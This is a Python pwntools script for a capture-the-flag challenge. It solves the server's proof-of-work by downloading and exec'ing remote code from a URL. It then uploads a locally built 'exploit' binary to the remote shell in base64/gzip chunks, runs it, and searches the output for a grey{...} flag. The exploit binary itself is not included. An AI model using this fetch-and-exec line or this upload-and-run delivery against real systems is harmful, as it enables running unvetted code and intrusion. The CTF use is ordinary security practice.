#!/usr/bin/env python3
from pwn import *
import base64
import gzip
import pathlib
import re
import subprocess
import sys
import time

HOST = "challs.nusgreyhats.org"
PORT = 31367
HERE = pathlib.Path(__file__).resolve().parent
BIN = HERE / "exploit"
POW_RE = re.compile(rb"solve (s\.[A-Za-z0-9+/=._-]+)")


def wait_shell(io):
    data = io.recvuntil(b"Solution? ", timeout=20)
    m = POW_RE.search(data)
    if m:
        chal = m.group(1).decode()
        sol = subprocess.check_output(
            [sys.executable, "-c",
             "import urllib.request,sys; exec(urllib.request.urlopen('https://goo.gle/kctf-pow').read())",
             "solve", chal],
            timeout=80,
        ).strip()
        io.sendline(sol)
    elif b"Solution? " in data:
        raise RuntimeError("PoW prompt found but challenge token was not parsed")

    data += io.recvuntil(b"$ ", timeout=45)
    if b"$ " not in data:
        data += io.recvrepeat(2)
    return data


def upload(io, blob):
    packed = base64.b64encode(gzip.compress(blob, compresslevel=9)).decode()
    io.sendline(b"cat >/tmp/gn.b64 <<'EOF'")
    for i in range(0, len(packed), 768):
        io.sendline(packed[i:i + 768].encode())
    io.sendline(b"EOF")
    io.sendline(b"base64 -d /tmp/gn.b64 >/tmp/gn.gz")
    io.sendline(b"gzip -d /tmp/gn.gz")
    io.sendline(b"chmod +x /tmp/gn")


def main():
    if not BIN.exists():
        raise SystemExit(f"missing {BIN}; build exploit first")
    blob = BIN.read_bytes()
    context.log_level = "info"
    io = remote(HOST, PORT)
    wait_shell(io)
    io.sendline(b"stty -echo")
    io.recvuntil(b"$ ", timeout=5)
    upload(io, blob)
    io.recvuntil(b"$ ", timeout=10)
    io.sendline(b"/tmp/gn")
    out = b""
    end = time.time() + 90
    m = None
    while time.time() < end:
        chunk = io.recv(timeout=2)
        if chunk:
            out += chunk
            m = re.search(rb"grey\{[^}\r\n]*\}", out)
            if m:
                break
        elif b"ok=0" in out:
            break
    sys.stdout.buffer.write(out[-4096:])
    io.close()
    if not m:
        raise SystemExit(1)
    print(m.group(0).decode())


if __name__ == "__main__":
    main()
